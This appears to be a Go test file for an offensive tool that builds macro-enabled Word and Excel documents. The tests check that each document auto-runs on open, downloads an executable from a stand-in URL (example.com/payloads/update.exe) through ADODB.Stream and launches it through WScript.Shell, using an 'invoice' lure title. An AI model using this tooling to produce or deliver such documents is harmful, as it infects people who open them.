package payload

import (
	"archive/zip"
	"bytes"
	"encoding/binary"
	"strings"
	"testing"
	"unicode/utf16"
)

func readCFBStreams(t *testing.T, data []byte) map[string][]byte {
	t.Helper()
	if len(data) < 512 || !bytes.Equal(data[:8], []byte{0xD0, 0xCF, 0x11, 0xE0, 0xA1, 0xB1, 0x1A, 0xE1}) {
		t.Fatalf("not a CFB file: % x", data[:min(8, len(data))])
	}
	sectorSize := 1 << binary.LittleEndian.Uint16(data[30:32])
	miniSectorSize := 1 << binary.LittleEndian.Uint16(data[32:34])
	numFAT := int(binary.LittleEndian.Uint32(data[44:48]))
	firstDir := binary.LittleEndian.Uint32(data[48:52])
	cutoff := binary.LittleEndian.Uint32(data[56:60])
	firstMiniFAT := binary.LittleEndian.Uint32(data[60:64])
	difat := make([]uint32, 109)
	for i := range difat {
		difat[i] = binary.LittleEndian.Uint32(data[76+i*4:])
	}
	sector := func(i uint32) []byte {
		off := 512 + int(i)*sectorSize
		if off+sectorSize > len(data) {
			t.Fatalf("sector %d out of range", i)
		}
		return data[off : off+sectorSize]
	}
	fat := make([]uint32, 0, numFAT*128)
	for i := 0; i < numFAT; i++ {
		sec := sector(difat[i])
		for j := 0; j < 128; j++ {
			fat = append(fat, binary.LittleEndian.Uint32(sec[j*4:]))
		}
	}
	var dirData []byte
	for sec := firstDir; sec != 0xFFFFFFFE && sec != 0xFFFFFFFF; sec = fat[sec] {
		dirData = append(dirData, sector(sec)...)
	}
	type entry struct {
		name               string
		typ                byte
		left, right, child uint32
		start              uint32
		size               uint64
	}
	entries := make([]entry, 0, len(dirData)/128)
	for off := 0; off+128 <= len(dirData); off += 128 {
		e := dirData[off : off+128]
		nameLen := int(binary.LittleEndian.Uint16(e[64:66]))
		name := ""
		if nameLen >= 2 {
			u := make([]uint16, 0, nameLen/2-1)
			for i := 0; i+1 < nameLen-2; i += 2 {
				u = append(u, binary.LittleEndian.Uint16(e[i:i+2]))
			}
			name = string(utf16.Decode(u))
		}
		entries = append(entries, entry{
			name:  name,
			typ:   e[66],
			left:  binary.LittleEndian.Uint32(e[68:72]),
			right: binary.LittleEndian.Uint32(e[72:76]),
			child: binary.LittleEndian.Uint32(e[76:80]),
			start: binary.LittleEndian.Uint32(e[116:120]),
			size:  binary.LittleEndian.Uint64(e[120:128]),
		})
	}
	if len(entries) == 0 || entries[0].typ != 5 {
		t.Fatal("missing root entry")
	}
	root := entries[0]
	var miniStream []byte
	for sec := root.start; sec != 0xFFFFFFFE && sec != 0xFFFFFFFF; sec = fat[sec] {
		miniStream = append(miniStream, sector(sec)...)
	}
	var miniFAT []uint32
	for sec := firstMiniFAT; sec != 0xFFFFFFFE && sec != 0xFFFFFFFF; sec = fat[sec] {
		s := sector(sec)
		for j := 0; j < 128; j++ {
			miniFAT = append(miniFAT, binary.LittleEndian.Uint32(s[j*4:]))
		}
	}
	readStream := func(start uint32, size uint64) []byte {
		out := make([]byte, 0, size)
		if size < uint64(cutoff) {
			for sec := start; sec != 0xFFFFFFFE && sec != 0xFFFFFFFF && uint64(len(out)) < size; sec = miniFAT[sec] {
				off := int(sec) * miniSectorSize
				if off+miniSectorSize > len(miniStream) {
					t.Fatalf("mini sector %d out of range", sec)
				}
				out = append(out, miniStream[off:off+miniSectorSize]...)
			}
		} else {
			for sec := start; sec != 0xFFFFFFFE && sec != 0xFFFFFFFF && uint64(len(out)) < size; sec = fat[sec] {
				out = append(out, sector(sec)...)
			}
		}
		if uint64(len(out)) < size {
			t.Fatalf("stream truncated: got %d want %d", len(out), size)
		}
		return out[:size]
	}
	streams := map[string][]byte{}
	var walk func(id uint32, prefix string)
	walk = func(id uint32, prefix string) {
		if id == 0xFFFFFFFF || int(id) >= len(entries) {
			return
		}
		e := entries[id]
		walk(e.left, prefix)
		path := prefix + e.name
		switch e.typ {
		case 1:
			walk(e.child, path+"/")
		case 2:
			streams[path] = readStream(e.start, e.size)
		}
		walk(e.right, prefix)
	}
	walk(root.child, "")
	return streams
}

func TestBuildMacroDocumentDocmAndXlsm(t *testing.T) {
	cases := []struct {
		kind, vbaPath, module, event string
	}{
		{"docm", "word/vbaProject.bin", "ThisDocument", "Document_Open"},
		{"xlsm", "xl/vbaProject.bin", "ThisWorkbook", "Workbook_Open"},
	}
	for _, tc := range cases {
		t.Run(tc.kind, func(t *testing.T) {
			out, err := BuildMacroDocument(tc.kind, "https://example.com/payloads/update.exe", "update.exe", "Q3 Invoice")
			if err != nil {
				t.Fatalf("BuildMacroDocument: %v", err)
			}
			zr, err := zip.NewReader(bytes.NewReader(out), int64(len(out)))
			if err != nil {
				t.Fatalf("not a readable zip: %v", err)
			}
			files := map[string][]byte{}
			for _, f := range zr.File {
				rc, err := f.Open()
				if err != nil {
					t.Fatalf("open %s: %v", f.Name, err)
				}
				var buf bytes.Buffer
				if _, err := buf.ReadFrom(rc); err != nil {
					t.Fatalf("read %s: %v", f.Name, err)
				}
				_ = rc.Close()
				files[f.Name] = buf.Bytes()
			}
			if _, ok := files[tc.vbaPath]; !ok {
				t.Fatalf("missing %s in package", tc.vbaPath)
			}
			ct := string(files["[Content_Types].xml"])
			if !strings.Contains(ct, "macroEnabled.main+xml") || !strings.Contains(ct, "vbaProject") {
				t.Fatalf("content types do not declare a macro-enabled document: %s", ct)
			}
			vba := files[tc.vbaPath]
			streams := readCFBStreams(t, vba)
			for _, want := range []string{"PROJECT", "PROJECTwm", "VBA/dir", "VBA/_VBA_PROJECT", "VBA/" + tc.module} {
				if _, ok := streams[want]; !ok {
					t.Fatalf("vbaProject.bin missing stream %q (have %v)", want, keysOf(streams))
				}
			}
			project := string(streams["PROJECT"])
			if !strings.Contains(project, "Document="+tc.module+"/&H00000000") {
				t.Fatalf("PROJECT stream does not declare %s: %s", tc.module, project)
			}
			if !strings.Contains(project, "CMG=\"") || !strings.Contains(project, "DPB=\"") || !strings.Contains(project, "GC=\"") {
				t.Fatalf("PROJECT stream missing protection fields: %s", project)
			}
			dirRaw, err := ovbaDecompress(streams["VBA/dir"])
			if err != nil {
				t.Fatalf("decompress dir: %v", err)
			}
			if !bytes.Contains(dirRaw, []byte(tc.module)) {
				t.Fatalf("dir stream does not mention module %s", tc.module)
			}
			srcRaw, err := ovbaDecompress(streams["VBA/"+tc.module])
			if err != nil {
				t.Fatalf("decompress module: %v", err)
			}
			src := string(srcRaw)
			for _, want := range []string{tc.event, "https://example.com/payloads/update.exe", "update.exe", "ADODB.Stream", "WScript.Shell"} {
				if !strings.Contains(src, want) {
					t.Fatalf("module source missing %q:\n%s", want, src)
				}
			}
			if !bytes.Contains(srcRaw, []byte("\r\n")) {
				t.Fatal("module source is not CRLF-terminated")
			}
		})
	}
}

func keysOf(m map[string][]byte) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	return out
}

func TestBuildMacroDocumentRejections(t *testing.T) {
	bad := []struct {
		name, kind, url, file, title string
	}{
		{"bad kind", "pptm", "https://example.com/a.exe", "a.exe", "T"},
		{"empty url", "docm", "", "a.exe", "T"},
		{"ftp url", "docm", "ftp://example.com/a.exe", "a.exe", "T"},
		{"relative url", "docm", "example.com/a.exe", "a.exe", "T"},
		{"newline url", "docm", "https://example.com/a\n.exe", "a.exe", "T"},
		{"quote url", "docm", `https://example.com/a".exe`, "a.exe", "T"},
		{"overlong url", "docm", "https://example.com/" + strings.Repeat("a", macroMaxURL), "a.exe", "T"},
		{"bad filename", "docm", "https://example.com/a.exe", `sub\a.exe`, "T"},
		{"reserved filename", "docm", "https://example.com/a.exe", "a?.exe", "T"},
		{"non-ascii filename", "docm", "https://example.com/a.exe", "a\u00e9.exe", "T"},
		{"newline title", "docm", "https://example.com/a.exe", "a.exe", "a\nb"},
		{"xml ctrl title", "docm", "https://example.com/a.exe", "a.exe", "a\x01b"},
		{"xml vt title", "xlsm", "https://example.com/a.exe", "a.exe", "a\x0bb"},
		{"xml ff title", "docm", "https://example.com/a.exe", "a.exe", "a\x0cb"},
		{"xml us title", "xlsm", "https://example.com/a.exe", "a.exe", "a\x1fb"},
		{"xml del title", "docm", "https://example.com/a.exe", "a.exe", "a\x7fb"},
		{"overlong title", "docm", "https://example.com/a.exe", "a.exe", strings.Repeat("x", macroMaxTitle+1)},
	}
	for _, tc := range bad {
		if _, err := BuildMacroDocument(tc.kind, tc.url, tc.file, tc.title); err == nil {
			t.Errorf("%s: BuildMacroDocument accepted invalid input", tc.name)
		}
	}
	// Defaults: empty filename and title are allowed.
	if _, err := BuildMacroDocument("docm", "https://example.com/a.exe", "", ""); err != nil {
		t.Errorf("defaults refused: %v", err)
	}
	// Tab is the only C0 control XML 1.0 permits; a title containing it is valid.
	if _, err := BuildMacroDocument("docm", "https://example.com/a.exe", "a.exe", "Q1\tRevenue"); err != nil {
		t.Errorf("tab in title refused: %v", err)
	}
}

func TestOVBACompressRoundTrip(t *testing.T) {
	for _, n := range []int{1, 8, 9, 100, 1000, 3000, 4093, 4094, 4095, 4096, 4097, 8192} {
		text := strings.Repeat("Attribute VB_Name = \"Module1\"\r\nPrivate Sub Test()\r\n    MsgBox \"hello\"\r\nEnd Sub\r\n", n/80+1)
		data := []byte(text)[:n]
		compressed := ovbaCompress(data)
		got, err := ovbaDecompress(compressed)
		if err != nil {
			t.Fatalf("n=%d: decompress: %v", n, err)
		}
		if !bytes.Equal(got, data) {
			t.Fatalf("n=%d: round trip mismatch (got %d bytes)", n, len(got))
		}
	}
}

func TestOVBAEncryptKnownVectors(t *testing.T) {
	const clsid = "{9E394C0B-697E-4AEE-9FA6-446F51FB30DC}"
	cases := []struct {
		data []byte
		want string
	}{
		{[]byte{0, 0, 0, 0}, "00021b191f191f191f191f"},
		{[]byte{0}, "00021b1c1c1c1c1c"},
		{[]byte{0xFF}, "00021b1c1c1c1ce3"},
	}
	for _, tc := range cases {
		got := ovbaHex(ovbaEncrypt(clsid, tc.data, 0))
		if got != strings.ToUpper(tc.want) {
			t.Errorf("encrypt(%x) = %s, want %s", tc.data, got, strings.ToUpper(tc.want))
		}
	}
}
